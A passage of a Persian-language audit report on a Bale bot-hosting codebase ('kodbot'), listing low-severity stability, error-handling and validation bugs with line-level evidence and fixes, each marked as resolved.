- **توضیح مشکل:** stdout/stderr ربات مستقیماً به یک فایل بدون سقف و بدون چرخش هدایت می‌شود و RLIMIT_FSIZE=200MB روی همان fd اعمال می‌شود. پایتون SIGXFSZ را نادیده می‌گیرد، پس پس از ۲۰۰MB هر print/نوشتن در stdout با OSError [Errno 27] File too large شکست می‌خورد و معمولاً ربات کرش می‌کند (که در شمارنده‌ی G1-04 هم حساب می‌شود). قابلیت پلن log_retention_days فقط نمایش داده می‌شود و هیچ‌جا اعمال نمی‌شود.
- **شرایط وقوع:** ربات پرلاگ که مدت طولانی بدون ری‌استارت اجرا می‌شود.
- **تأثیر احتمالی:** کرش دوره‌ای ربات‌های سالم، مصرف تا ۲۰۰MB دیسک Volume برای هر ربات.
- **دلیل قرار گرفتن در سطح عادی:** رفتار نادرست در شرایط خاص = عادی.
- **راهکار اصلاح:** چرخش ساده هنگام start (مثلاً اگر حجم بیشتر از N مگابایت، انتقال به .1) به‌علاوه‌ی بررسی دوره‌ای حجم در watchdog و truncate امن به بخش انتهایی؛ یا سقف جدا برای لاگ کمتر از RLIMIT_FSIZE.
- **شواهد:** کد: L112 'lf = open(log_file, 'w')'، L142 'resource.setrlimit(resource.RLIMIT_FSIZE, (200 * 1024 * 1024, ...))'، L154-L155 'stdout=lf, stderr=lf'. ripgrep: log_retention_days فقط در config/plans.py و subscription.py L49 (نمایش).
- **وضعیت اصلاح:** ✅ رفعشده (جزئیات: FINAL_REFACTORING_AND_AUDIT_REPORT.md)

### L-28 — توقف ربات فقط پروسه‌ی اصلی را می‌کشد، نه زیرپروسه‌های آن

- **دسته:** پایداری | **اطمینان:** بالا | **منبع (بخشهای ممیزی):** G1-10
- **فایل و محل دقیق:**
  - `kodbot/services/hosting/process.py` — _terminate_bot_process (L52-L69)؛ _apply_resource_limits (L145)
- **توضیح مشکل:** ربات با os.setsid() رهبر گروه پروسه‌ی جدید می‌شود، ولی توقف فقط با proc.terminate()/kill() و os.kill(pid) روی همان pid انجام می‌شود. زیرپروسه‌هایی که ربات ساخته (multiprocessing، ffmpeg، workerها) یتیم شده و به اجرا ادامه می‌دهند.
- **شرایط وقوع:** ربات‌هایی که زیرپروسه می‌سازند؛ هنگام stop/restart/delete/update.
- **تأثیر احتمالی:** پروسه‌های یتیم مصرف‌کننده‌ی منابع که از UI قابل توقف نیستند و پس از حذف ربات هم کار می‌کنند.
- **دلیل قرار گرفتن در سطح عادی:** مشکل محدود به ربات‌های خاص = عادی.
- **راهکار اصلاح:** استفاده از os.killpg(proc.pid, SIGTERM) و سپس SIGKILL برای کل گروه (همراه با اصلاح G1-02 برای اعتبارسنجی pid).
- **شواهد:** L54 'proc.terminate()'، L58 'proc.kill()'، L69 'os.kill(pid, 9)'؛ L145 'os.setsid()'.
- **وضعیت اصلاح:** ✅ رفعشده (جزئیات: FINAL_REFACTORING_AND_AUDIT_REPORT.md)

### L-29 — فهرست دیتابیس‌ها سقف ندارد و برای هر فایل به‌صورت همگام اتصال SQLite باز می‌کند

- **دسته:** عملکرد | **اطمینان:** بالا | **منبع (بخشهای ممیزی):** G2-12
- **فایل و محل دقیق:**
  - `kodbot/services/hosting/databases.py` — list_bot_db_files (L34-L52)؛ مصرف در handlers/hosting/database.py handle_bot_db (L58-L70) و _db_pick_or_continue (L85-L96)
- **فایلهای مرتبط دیگر:** `kodbot/handlers/hosting/database.py`, `kodbot/services/hosting/db_files.py`
- **توضیح مشکل:** find_db_files همه‌ی فایل‌های .db تا عمق ۳ را برمی‌گرداند و list_bot_db_files برای هر کدام _count_db_tables (اتصال ro) را در ترد پردازش آپدیت اجرا می‌کند. رباتی که برای هر کاربر/چت یک فایل sqlite می‌سازد (الگوی رایج) صدها/هزاران فایل دارد: هر باز کردن منوی دیتابیس کند می‌شود، متن پیام از سقف طول بله بیشتر و edit_message ناموفق می‌شود، کل فهرست در state bot_db_pick ذخیره می‌شود و فقط ۲۰ مورد اول قابل انتخاب‌اند.
- **شرایط وقوع:** ربات با تعداد زیاد فایل دیتابیس.
- **تأثیر احتمالی:** منوی دیتابیس برای آن ربات عملاً از کار می‌افتد و ترد پردازش آپدیت مشغول می‌شود.
- **دلیل قرار گرفتن در سطح عادی:** محدود به ربات‌های خاص و منوی مدیریتی خودشان → عادی.
- **راهکار اصلاح:** list_bot_db_files پارامتر سقف (مثلاً ۵۰) بگیرد و تعداد کل را هم برگرداند؛ شمارش جدول فقط برای موارد نمایش‌داده‌شده انجام شود؛ هندلر متن را کوتاه کند و برای بیش از ۲۰ مورد صفحه‌بندی/«همه» ارائه دهد.
- **شواهد:** کد L41-L51: حلقه روی find_db_files(bot_dir) بدون محدودیت با `"tables": _count_db_tables(p)`؛ db_files.py L55-L63 بدون سقف تعداد؛ handlers/hosting/database.py L92 `files[:20]` در حالی که L91 کل فهرست را در state می‌گذارد.
- **وضعیت اصلاح:** ✅ رفعشده (جزئیات: FINAL_REFACTORING_AND_AUDIT_REPORT.md)

### L-30 — خواندن کامل فایل لاگ (تا ۲۰۰MB) در حافظه برای نمایش چند خط آخر

- **دسته:** عملکرد | **اطمینان:** بالا | **منبع (بخشهای ممیزی):** G1-12
- **فایل و محل دقیق:**
  - `kodbot/services/hosting/logs.py` — read_bot_log_tail (L192-L195)؛ _render_html_log_from_file (L83-L93)
- **توضیح مشکل:** read_bot_log_tail ابتدا f.read() کل فایل را می‌خواند و بعد ۲۰۰۰۰ کاراکتر آخر را برمی‌دارد؛ _render_html_log_from_file هم کل فایل را splitlines می‌کند و برای هر خط dict می‌سازد و فقط ۲۵۰ خط آخر را استفاده می‌کند.
- **شرایط وقوع:** شکست استقرار دوباره/آپدیت (read_bot_log_tail) یا درخواست لاگ HTML توسط ادمین روی ربات پرلاگ.
- **تأثیر احتمالی:** جهش حافظه و CPU در پروسه‌ی اصلی (چند صد مگابایت برای هر درخواست).
- **دلیل قرار گرفتن در سطح عادی:** مصرف غیرضروری منابع در شرایط خاص = عادی.
- **راهکار اصلاح:** seek به انتهای فایل منهای سقف بایت (مثلاً 64KB) و خواندن فقط همان بخش در هر دو تابع.
- **شواهد:** L193 'data = f.read()[-20000:]'؛ L84 'for ln in f.read().splitlines():' و L98 'lines[-250:]'.
- **وضعیت اصلاح:** ✅ رفعشده (جزئیات: FINAL_REFACTORING_AND_AUDIT_REPORT.md)

### L-31 — حلقه‌ی اصلی پاسخ ok:false از getUpdates (401/409) را بی‌صدا نادیده می‌گیرد و نبود BOT_TOKEN بررسی نمی‌شود

- **دسته:** مدیریت خطا | **اطمینان:** بالا | **منبع (بخشهای ممیزی):** G7-20
- **فایل و محل دقیق:**
  - `kodbot/app.py` — main (L100-L105)؛ config/settings.py L12-L13
- **فایلهای مرتبط دیگر:** `kodbot/config/settings.py`
- **توضیح مشکل:** اگر BOT_TOKEN تنظیم نشده باشد BASE_URL به botNone اشاره می‌کند؛ getUpdates پاسخ 401 می‌دهد و حلقه هر ۵ ثانیه بدون هیچ لاگی دوباره تلاش می‌کند. خطای 409 (اجرای هم‌زمان دو نمونه در دیپلوی هم‌پوشان Railway) هم دیده نمی‌شود.
- **شرایط وقوع:** env ناقص، توکن باطل‌شده، یا دو نمونه‌ی هم‌زمان.
- **تأثیر احتمالی:** ربات بی‌صدا از کار می‌افتد و تشخیص مشکل دشوار است.
- **دلیل قرار گرفتن در سطح عادی:** مشکل قابل‌تشخیص/عملیاتی بدون اثر امنیتی.
- **راهکار اصلاح:** در settings نبود BOT_TOKEN با log.error و خروج fail-fast در main؛ در حلقه description/error_code پاسخ ok:false (بدون URL) لاگ شود با backoff.
- **شواهد:** کد L102-L105: `if not result.get("ok"): time.sleep(5); continue` بدون لاگ؛ settings L12-L13: `TOKEN = os.getenv("BOT_TOKEN")`، `BASE_URL = f"https://tapi.bale.ai/bot{TOKEN}"`.
- **وضعیت اصلاح:** ✅ رفعشده (جزئیات: FINAL_REFACTORING_AND_AUDIT_REPORT.md)

### L-32 — _send_md_safe در هر خطا (حتی timeout شبکه) دوباره ارسال می‌کند و _edit_md_safe نتیجه‌ی تلاش اول را برمی‌گرداند

- **دسته:** مدیریت خطا | **اطمینان:** بالا | **منبع (بخشهای ممیزی):** G7-19
- **فایل و محل دقیق:**
  - `kodbot/bale/messaging.py` — _send_md_safe (L20-L25)، _edit_md_safe (L28-L34)
- **توضیح مشکل:** fallback بدون Markdown برای هر ok=False اجرا می‌شود، از جمله ReadTimeout (که ممکن است پیام اول تحویل شده باشد) و 429؛ نتیجه پیام تکراری یا تلاش بی‌فایده. _edit_md_safe همیشه res اول (شکست‌خورده) را برمی‌گرداند حتی اگر fallback موفق شود.
- **شرایط وقوع:** کندی/timeout شبکه یا rate limit هنگام ارسال پیام‌های hosting (deploy/update/database).
- **تأثیر احتمالی:** پیام‌های تکراری برای کاربر/مدیر (مثلاً اعلان درخواست آپدیت دوبار)؛ مقدار بازگشتی گمراه‌کننده.
- **دلیل قرار گرفتن در سطح عادی:** رفتار ناسازگار در حالت‌های خاص، بدون اثر داده‌ای.
- **راهکار اصلاح:** fallback فقط وقتی پاسخ بله واقعاً خطای parse بود (ok=False همراه description/error_code=400) انجام شود، نه برای خطای transport؛ _edit_md_safe نتیجه‌ی fallback را برگرداند.
- **شواهد:** کد L22-L24: `res = send_message(...)`؛ `if not res.get("ok"): res = _send_plain(...)`؛ api() برای استثنای شبکه {'ok': False, 'error': ...} برمی‌گرداند (client.py L19-L21). L29-L34: مقدار api(...) fallback دور ریخته و `return res` اول.
- **وضعیت اصلاح:** ✅ رفعشده (جزئیات: FINAL_REFACTORING_AND_AUDIT_REPORT.md)

### L-33 — خطاهای غیر DeployError هنگام استخراج zip دیتابیس بدون پیام به کاربر

- **دسته:** مدیریت خطا | **اطمینان:** بالا | **منبع (بخشهای ممیزی):** G3-13
- **فایل و محل دقیق:**
  - `kodbot/handlers/hosting/database.py` — handle_bot_db_file (L332-L336)
- **فایلهای مرتبط دیگر:** `kodbot/services/hosting/databases.py`
- **توضیح مشکل:** فقط DeployError گرفته می‌شود؛ extract_db_files_from_zip (services/hosting/databases.py L300-L342) برخلاف extract_zip_safely خطاهای zipfile.BadZipFile، zlib.error، NotImplementedError (روش فشرده‌سازی پشتیبانی‌نشده)، EOFError و OSError حین zf.open/read را به DeployError تبدیل نمی‌کند؛ استثنا تا process_update بالا می‌رود، staging در finally پاک می‌شود ولی کاربر پاسخی نمی‌گیرد (state همچنان bot_db_wait_file).
- **شرایط وقوع:** آپلود zip خراب یا با فشرده‌سازی غیرمعمول در جریان آپلود/جایگزینی DB.
- **تأثیر احتمالی:** تجربه‌ی بد کاربر و لاگ خطا؛ بدون از دست رفتن داده.
- **دلیل قرار گرفتن در سطح عادی:** مدیریت ناقص خطا روی ورودی غیرعادی؛ عادی.
- **راهکار اصلاح:** در extract_db_files_from_zip همان الگوی extract_zip_safely: گرفتن (zipfile.BadZipFile, RuntimeError, NotImplementedError, EOFError, OSError, ValueError, zlib.error) و تبدیل به DeployError با پیام فارسی.
- **شواهد:** database.py L332-L336: try: items = extract_db_files_from_zip(...) except DeployError؛ services/hosting/staging.py L218-L219 الگوی تبدیل خطاها در extract_zip_safely.
- **وضعیت اصلاح:** ✅ رفعشده (جزئیات: FINAL_REFACTORING_AND_AUDIT_REPORT.md)

### L-34 — تأیید استقرار رباتی که صاحبش حذف کرده یا شکست راه‌اندازی: استثنا یا پیام موفقیت نادرست

- **دسته:** مدیریت خطا | **اطمینان:** بالا | **منبع (بخشهای ممیزی):** G3-08
- **فایل و محل دقیق:**
  - `kodbot/handlers/hosting/deploy.py` — handle_admin_approve_deploy (L254-L293)
- **فایلهای مرتبط دیگر:** `kodbot/services/hosting/lifecycle.py`
- **توضیح مشکل:** صاحب می‌تواند ربات pending را حذف کند (delete_bot_service با need_manageable=False) ولی درخواست deploy مربوطه لغو نمی‌شود (cancel_pending_updates_for_bot فقط deploy_update را لغو می‌کند). تأیید بعدی: UPDATE روی ردیف ناموجود، درخواست approved می‌شود، bot برابر None است و bot['file_path'] در L271 TypeError می‌دهد و مدیر هیچ پاسخی نمی‌گیرد. همچنین اگر start_bot_process مقدار None برگرداند (استثنا در Popen)، status همچنان running می‌ماند و هر دو پیام «تایید و اجرا شد» ارسال می‌شود.
- **شرایط وقوع:** حذف ربات pending توسط صاحب و سپس کلیک تأیید توسط مدیر؛ یا خطای راه‌اندازی پروسه.
- **تأثیر احتمالی:** وضعیت نادرست درخواست، بی‌خبری مدیر و پیام گمراه‌کننده به کاربر.
- **دلیل قرار گرفتن در سطح عادی:** خطای مدیریت‌نشده در شرایط خاص بدون اثر امنیتی؛ عادی.
- **راهکار اصلاح:** همراه با claim اتمیک G3-03، وجود ربات و status='pending' بررسی شود وگرنه درخواست cancelled و به مدیر اطلاع داده شود؛ delete_bot_service درخواست‌های deploy باز همان ربات را نیز cancelled کند؛ نتیجه‌ی None به status=error و پیام شکست تبدیل شود.
- **شواهد:** deploy.py L257-L268 (UPDATE سپس SELECT بدون بررسی None) و L271 bot['file_path']؛ lifecycle.py L157 need_manageable=False و L185 cancel_pending_updates_for_bot؛ updates.py L209 فقط type='deploy_update'.
- **وضعیت اصلاح:** ✅ رفعشده (جزئیات: FINAL_REFACTORING_AND_AUDIT_REPORT.md)

### L-35 — callback_data ناقص/نامعتبر استثنا می‌دهد (ValueError/IndexError/KeyError) و کاربر بی‌پاسخ می‌ماند

- **دسته:** مدیریت خطا | **اطمینان:** تأییدشده | **منبع (بخشهای ممیزی):** G4_routes-16
- **فایل و محل دقیق:**
  - `kodbot/handlers/router.py` — handle_callback_query (L50-L73) و همه‌ی شاخه‌های int(data.split(':')[1]) / parts[2] در routes/*.py
- **توضیح مشکل:** تقریباً همه‌ی شاخه‌های پیشوندی int(...) یا parts[2] را بدون اعتبارسنجی اجرا می‌کنند (مثلاً bot_env_show:5 بدون بخش سوم -> IndexError، view_request:x -> ValueError). استثنا در app.process_update فقط با traceback لاگ می‌شود. در router، query['message'] (L54-L55) پیش از answer_callback خوانده می‌شود؛ برای callbackهای بدون message (پیام inline) KeyError رخ می‌دهد و callback هرگز answer نمی‌شود. این همان مورد «malformed callback data raises» در REFACTORING_REPORT §12 است و هنوز پابرجاست.
- **شرایط وقوع:** ارسال callback دست‌ساز یا ناقص.
- **تأثیر احتمالی:** لاگ‌های پر از traceback (امکان پرکردن لاگ با درخواست انبوه)، چرخش بی‌پایان دکمه برای کاربر؛ اثر امنیتی ندارد.
- **دلیل قرار گرفتن در سطح عادی:** خطا روی ورودی غیرعادی با اثر محدود؛ «عادی».
- **راهکار اصلاح:** یک تابع parse امن در routes/base.py که در صورت نامعتبر بودن None برگرداند و شاخه‌ها از آن استفاده کنند (H02)؛ در router، answer_callback پیش از دسترسی به query['message'] و دسترسی امن با .get؛ استثناهای parse با یک خط هشدار کوتاه لاگ شوند.
- **شواهد:** router.py L52-L57: data = query.get("data", ""); chat_id = query["message"]["chat"]["id"]; msg_id = query["message"]["message_id"]; answer_callback(query["id"]). hosting.py: _p = data.split(":", 2); handle_bot_env_show(query, int(_p[1]), _p[2]). app.py process_update: except Exception as e: log.error(... traceback.format_exc()).
- **وضعیت اصلاح:** ✅ رفعشده (جزئیات: FINAL_REFACTORING_AND_AUDIT_REPORT.md)

### L-36 — project_id کهنه در state پس از حذف پروژه باعث TypeError در پیش‌نمایش/دانلود می‌شود؛ حذف، رکوردهای وابسته را باقی می‌گذارد

- **دسته:** مدیریت خطا | **اطمینان:** تأییدشده | **منبع (بخشهای ممیزی):** G6-10
- **فایل و محل دقیق:**
  - `kodbot/handlers/web/projects.py` — handle_web_preview (L215-L228)، handle_web_download (L271-L289)، handle_web_delete_confirm (L402-L415)
- **توضیح مشکل:** handle_web_preview و handle_web_download نتیجه‌ی SELECT را بدون بررسی None استفاده می‌کنند (proj['name'] / proj['project_name']). handle_web_delete_confirm پروژه را حذف می‌کند ولی state web_editing با همان project_id را پاک نمی‌کند و ردیف‌های web_project_versions/web_project_shares را هم حذف نمی‌کند؛ پس بعد از حذف، دکمه‌های پیش‌نمایش/دانلود پیام قبلی استثنا می‌دهند و کاربر هیچ پاسخی نمی‌گیرد.
- **شرایط وقوع:** حذف پروژه و سپس زدن دکمه‌ی پیش‌نمایش/دانلود از پیام‌های قبلی؛ یا project_id نامعتبر در state.
- **تأثیر احتمالی:** استثنای بدون پاسخ به کاربر (فقط لاگ)، ردیف‌های یتیم در DB.
- **دلیل قرار گرفتن در سطح عادی:** خطای محدود در ورودی غیرمعمول؛ عادی.
- **راهکار اصلاح:** بررسی `if not proj:` با پیام «پروژه یافت نشد» در هر دو تابع؛ در handle_web_delete_confirm بررسی rowcount، حذف ردیف‌های وابسته در همان تراکنش و clear_state اگر state به همان پروژه اشاره دارد.
- **شواهد:** harness: پس از cb('web_delete_confirm:1')، state همچنان {'state':'web_editing','data':{'project_id':1}}؛ handle_web_preview → TypeError 'NoneType' object is not subscriptable؛ handle_web_download → همان TypeError.
- **وضعیت اصلاح:** ✅ رفعشده (جزئیات: FINAL_REFACTORING_AND_AUDIT_REPORT.md)

### L-37 — دسترسی مستقیم به PLANS[plan] و u['plan'] بدون بررسی None/کلید نامعتبر

- **دسته:** مدیریت خطا | **اطمینان:** بالا | **منبع (بخشهای ممیزی):** G6-22
- **فایل و محل دقیق:**
  - `kodbot/handlers/web/projects.py` — handle_web_new_project (L105-L109)؛ handle_web_assistant_menu L44؛ handlers/commerce/subscription.py handle_sub_menu L22
- **فایلهای مرتبط دیگر:** `kodbot/handlers/commerce/subscription.py`
- **توضیح مشکل:** handle_web_new_project با `u = get_user(user_id); plan = u['plan']` روی کاربری که ردیف ندارد (اولین تعامل با callback از پیام قدیمی) TypeError می‌دهد و PLANS[plan] برای مقدار پلن ناشناخته KeyError؛ handle_sub_menu هم PLANS[current_plan] بدون get دارد. سایر توابع همین بخش (profile، web_assistant_menu) از PLANS.get(..., PLANS['free']) استفاده می‌کنند — ناسازگاری.
- **شرایط وقوع:** callback از کاربر بدون ردیف users یا با مقدار plan خارج از PLANS (داده‌ی قدیمی/دستی).
- **تأثیر احتمالی:** استثنا و عدم پاسخ به کاربر.
- **دلیل قرار گرفتن در سطح عادی:** خطای محدود در ورودی غیرمعمول؛ عادی.
- **راهکار اصلاح:** استفاده از تابع مشترک get_effective_plan(user_id) (access/plans.py) در همه‌ی این نقاط.
- **شواهد:** کد: projects.py L105-L109 `u = get_user(user_id)\n    plan = u["plan"]\n    ...\n    max_projects = PLANS[plan].get(...)`؛ subscription.py L22 `PLANS[current_plan]['name']`.
- **وضعیت اصلاح:** ✅ رفعشده (جزئیات: FINAL_REFACTORING_AND_AUDIT_REPORT.md)

### L-38 — شکست پس از Popen موفق، پروسه را در حال اجرا رها می‌کند ولی None برمی‌گرداند

- **دسته:** مدیریت خطا | **اطمینان:** بالا | **منبع (بخشهای ممیزی):** G1-16
- **فایل و محل دقیق:**
  - `kodbot/services/hosting/process.py` — start_bot_process (L152-L194)
- **توضیح مشکل:** اگر پس از Popen، UPDATE دیتابیس (L171-L176، مثلاً database is locked) استثنا دهد، except شمارنده را افزایش و پیام خطا ارسال می‌کند و None برمی‌گرداند در حالی که پروسه اجرا شده و در bot_processes ثبت است. فراخواننده‌ها (restart/redeploy) status را error و pid را NULL می‌کنند؛ watchdog ربات error را پایش نمی‌کند و پروسه بدون pid در DB می‌ماند.
- **شرایط وقوع:** قفل طولانی SQLite یا خطای غیرمنتظره بعد از Popen.
- **تأثیر احتمالی:** پروسه‌ی در حال اجرا با وضعیت error و پیام شکست نادرست به کاربر.
- **دلیل قرار گرفتن در سطح عادی:** مدیریت خطای ناقص در شرایط نادر = عادی.
- **راهکار اصلاح:** در except اگر proc ساخته شده بود همان‌جا متوقف شود (یا DB update در try جدا با بازگرداندن موفقیت)؛ lf بسته شود.
- **شواهد:** L161 'bot_processes[bot_id] = proc' پیش از L171 'with get_db() as conn: conn.execute(UPDATE ...)'؛ L185-L194 except بدون توقف proc.
- **وضعیت اصلاح:** ✅ رفعشده (جزئیات: FINAL_REFACTORING_AND_AUDIT_REPORT.md)

### L-39 — استثنای پیش‌بینی‌نشده در _do_lib_install درخواست را برای همیشه pending می‌گذارد و کاربر/مدیر مطلع نمی‌شوند

- **دسته:** مدیریت خطا | **اطمینان:** بالا | **منبع (بخشهای ممیزی):** G8-23
- **فایل و محل دقیق:**
  - `kodbot/services/libraries.py` — _do_lib_install (L18-L60)
- **توضیح مشکل:** فقط TimeoutExpired گرفته می‌شود؛ OSError از subprocess.run یا mkdir، یا sqlite3.OperationalError (database is locked) در ترد daemon بدون لاگ ساختاریافته از بین می‌رود و رکوردها pending می‌مانند (و طبق G8-07 دوباره قابل تایید هستند).
- **شرایط وقوع:** قفل DB زیر بار، خطای فایل‌سیستم Volume.
- **تأثیر احتمالی:** درخواست معلق، بدون پیام خطا.
- **دلیل قرار گرفتن در سطح عادی:** مدیریت خطای ناقص در شرایط خاص.
- **راهکار اصلاح:** بدنه‌ی ترد در try/except Exception با log.exception و ثبت status='failed' و اطلاع به کاربر/مدیر؛ ساختن نتیجه‌ی timeout با یک شیء ساده به‌جای type('obj', ...).
- **شواهد:** L27-L30: try: result = subprocess.run(...) except subprocess.TimeoutExpired: ... — هیچ except دیگری؛ ترد در handlers/libraries.py L111 و L169 با daemon=True و lambda ساخته می‌شود.
- **وضعیت اصلاح:** ✅ رفعشده (جزئیات: FINAL_REFACTORING_AND_AUDIT_REPORT.md)

### L-40 — پیام همگانی با نوع پیام پشتیبانی‌نشده (مکان، مخاطب و …) متن خالی همگانی می‌کند و پیش از ارسال واقعی «ارسال‌شده» ثبت می‌شود

- **دسته:** اعتبارسنجی | **اطمینان:** بالا | **منبع (بخشهای ممیزی):** G5-12
- **فایل و محل دقیق:**
  - `kodbot/handlers/admin/communication.py` — handle_broadcast_content (L30-L52)
- **توضیح مشکل:** اگر پیام متن، کپشن یا یکی از هفت نوع رسانه‌ی شناخته‌شده را نداشته باشد، text='' و media=None است و _broadcast_to_all_users برای همه sendMessage با متن خالی می‌فرستد (که بله رد می‌کند و تا ۳ بار هم retry می‌شود). news_items هم پیش از ارسال با broadcasted=1 و محتوای '[رسانه]' ثبت می‌شود.
- **شرایط وقوع:** مدیر در state broadcast_waiting_msg پیام مکان، مخاطب، نظرسنجی یا هر نوع دیگری می‌فرستد.
- **تأثیر احتمالی:** چهار درخواست بی‌فایده به ازای هر کاربر (فشار روی rate-limit)، گزارش «ناموفق: همه» و رکورد نادرست در news_items.
- **دلیل قرار گرفتن در سطح عادی:** خطای محدود روی ورودی غیرعادی → عادی.
- **راهکار اصلاح:** اگر نه متن داشت نه رسانه، پیام خطا بدهید و state را نگه دارید. news_items را بعد از ارسال و با نتیجه‌ی واقعی (ok>0) ثبت یا به‌روزرسانی کنید.
- **شواهد:** کد: L30-L45 فقط هفت نوع رسانه را تشخیص می‌دهد؛ L46-L50 درج news_items با broadcasted=1 پیش از `_broadcast_to_all_users(text, ..., media=media, retries=3)`. broadcast.py L94 برای media=None مستقیم `send_message(uid, text)` را صدا می‌زند.
- **وضعیت اصلاح:** ✅ رفعشده (جزئیات: FINAL_REFACTORING_AND_AUDIT_REPORT.md)

### L-41 — جستجوی کاربر با پیام بدون متن، یک کاربر تصادفی بدون یوزرنیم را نشان می‌دهد؛ اگر کاربر پیدا نشود، مدیر در state جستجو گیر می‌کند

- **دسته:** اعتبارسنجی | **اطمینان:** تأییدشده | **منبع (بخشهای ممیزی):** G5-10
- **فایل و محل دقیق:**
  - `kodbot/handlers/admin/users.py` — handle_admin_search_user (L96-L113)
- **توضیح مشکل:** برای پیام عکس یا استیکر، query_text برابر '' است و چون isdigit نیست، `SELECT * FROM users WHERE username=''` اجرا می‌شود. upsert_user برای کاربران بدون یوزرنیم '' ذخیره می‌کند، پس اولین کاربر بدون یوزرنیم نشان داده می‌شود. وقتی کاربر پیدا نشود، clear_state اجرا نمی‌شود و هر پیام بعدی مدیر هم جستجو حساب می‌شود و راه خروجی جز /menu یا /start ندارد.
- **شرایط وقوع:** مدیر در حالت جستجو رسانه یا متن خالی می‌فرستد، یا کاربری که دنبالش بوده وجود ندارد.
- **تأثیر احتمالی:** نمایش کاربر اشتباه به مدیر (که ممکن است رویش اقدام کند) و تجربه‌ی گیرکردن در FSM.
- **دلیل قرار گرفتن در سطح عادی:** خطای محدود روی ورودی غیرعادی → عادی.
- **راهکار اصلاح:** اگر query_text خالی بود، پیام «آیدی یا یوزرنیم را به‌صورت متن بفرستید» بدهید و state را نگه دارید. در حالت «یافت نشد» یا clear_state بزنید یا دکمه‌ی «🔙 مدیریت کاربران» را نشان دهید که state را پاک کند. برای یکدستی می‌توان از همان دکمه‌ی موجود استفاده کرد و clear_state را به آن اضافه کرد.
- **شواهد:** Harness: کاربر 555 بدون username. set_state(111,'admin_search_user') و پیام عکس بدون text → پاسخ «👤 *F L* آیدی: `555` یوزرنیم: @ندارد…». جستجوی '@nobody' → state همچنان 'admin_search_user' ماند و پیام بعدی 'hello' هم «❌ کاربر یافت نشد.» گرفت.
- **وضعیت اصلاح:** ✅ رفعشده (جزئیات: FINAL_REFACTORING_AND_AUDIT_REPORT.md)

### L-42 — جریان‌هایی که به همه‌ی مدیران پیام می‌دهند (تیکت، بازو استور) بدون سقف/ضدتکرار هستند؛ max_support_tickets اعمال نمی‌شود

- **دسته:** اعتبارسنجی | **اطمینان:** تأییدشده | **منبع (بخشهای ممیزی):** G6-21
- **فایل و محل دقیق:**
  - `kodbot/handlers/community/tickets.py` — handle_new_ticket (L41-L51)؛ handlers/routes/community.py ticket_message (L177-L196)؛ handlers/community/bot_store.py handle_bot_store_submit (L130-L168)
- **فایلهای مرتبط دیگر:** `kodbot/handlers/community/bot_store.py`, `kodbot/handlers/routes/community.py`
- **توضیح مشکل:** PLANS سقف max_support_tickets (رایگان=2) تعریف می‌کند ولی handle_new_ticket و ثبت تیکت هیچ بررسی ندارند؛ هر تیکت برای همه‌ی مدیران پیام می‌فرستد. handle_bot_store_submit هم اجازه‌ی ارسال مکرر همان ربات (بدون بررسی درخواست pending موجود) را می‌دهد و برای هر ارسال به همه‌ی مدیران پیام با دکمه می‌فرستد. طول متن‌ها هم محدود نیست (پیام مدیر بیش از ۴۰۹۶ کاراکتر شکست می‌خورد).
- **شرایط وقوع:** کاربر به‌طور مکرر تیکت یا درخواست بازو استور ثبت می‌کند.
- **تأثیر احتمالی:** اسپم مدیران، رشد جداول، و دور زدن قاعده‌ی پلن.
- **دلیل قرار گرفتن در سطح عادی:** سوءاستفاده‌ی محدود و اعمال‌نشدن قاعده‌ی پلن؛ عادی.
- **راهکار اصلاح:** در handle_new_ticket: شمارش تیکت‌های باز کاربر و مقایسه با max_support_tickets پلن مؤثر (بررسی تکرار در route ticket_message هنگام INSERT). در handle_bot_store_submit: رد اگر برای همان bot_id درخواست pending وجود دارد. محدود کردن طول ورودی‌ها (مثلاً ۱۰۰۰ کاراکتر).
- **شواهد:** ripgrep: max_support_tickets فقط در config/plans.py؛ bot_store.py L144-L149 INSERT بدون SELECT تکراری.
- **وضعیت اصلاح:** ✅ رفعشده (جزئیات: FINAL_REFACTORING_AND_AUDIT_REPORT.md)

### L-43 — callback دست‌ساز bot_db_pick:<id>:a در جریان جایگزینی باعث TypeError می‌شود؛ اندیس منفی پذیرفته می‌شود

- **دسته:** اعتبارسنجی | **اطمینان:** بالا | **منبع (بخشهای ممیزی):** G3-11
- **فایل و محل دقیق:**
  - `kodbot/handlers/hosting/database.py` — handle_bot_db_pick (L185-L204) و _db_dispatch_op (L121-L130، به‌ویژه L124)
- **توضیح مشکل:** دکمه‌ی «همه‌ی فایل‌ها» فقط وقتی allow_all است ساخته می‌شود، اما handle_bot_db_pick توکن 'a' را بدون توجه به op می‌پذیرد و targets=None می‌دهد؛ برای op='replace'، _db_dispatch_op در L124 مقدار targets[0] را می‌خواند و TypeError رخ می‌دهد؛ state در bot_db_pick باقی می‌ماند. همچنین int(token) منفی (مثلاً -1) پذیرفته و از انتهای لیست انتخاب می‌شود.
- **شرایط وقوع:** ارسال callback_data دست‌ساز توسط خود کاربر هنگام state bot_db_pick با op=replace.
- **تأثیر احتمالی:** فقط استثنای لاگ‌شده و جریان نیمه‌کاره برای همان کاربر؛ بدون اثر امنیتی یا داده.
- **دلیل قرار گرفتن در سطح عادی:** خطا روی ورودی غیرعادی بدون اثر حساس؛ عادی.
- **راهکار اصلاح:** allow_all در state ذخیره شود و در handle_bot_db_pick توکن 'a' فقط وقتی allow_all درست است پذیرفته شود؛ اندیس به 0 <= i < len(files) محدود شود.
- **شواهد:** database.py L93-L94 دکمه‌ی 'a' فقط با allow_all؛ L196-L197: if token == 'a': targets = None؛ L124: 'target_rel': targets[0]؛ L200 targets = [files[int(token)]] بدون بررسی منفی.
- **وضعیت اصلاح:** ✅ رفعشده (جزئیات: FINAL_REFACTORING_AND_AUDIT_REPORT.md)

### L-44 — اعتبارسنجی ناقص ورودی‌های عددی ادمین (isdigit با ارقام یونیکد، نبود سقف درصد/ساعت/امتیاز)

- **دسته:** اعتبارسنجی | **اطمینان:** تأییدشده | **منبع (بخشهای ممیزی):** G4_routes-17
- **فایل و محل دقیق:**
  - `kodbot/handlers/routes/admin.py` — route_state شاخه‌های admin_gift_points (L434-L443)، admin_deduct_points (L495-L509)، create_discount_* (L529-L565)، new_lottery_min_points (L574-L586)، admin_change_required_invites (L469-L478)، admin_edit_price (L479-L494)
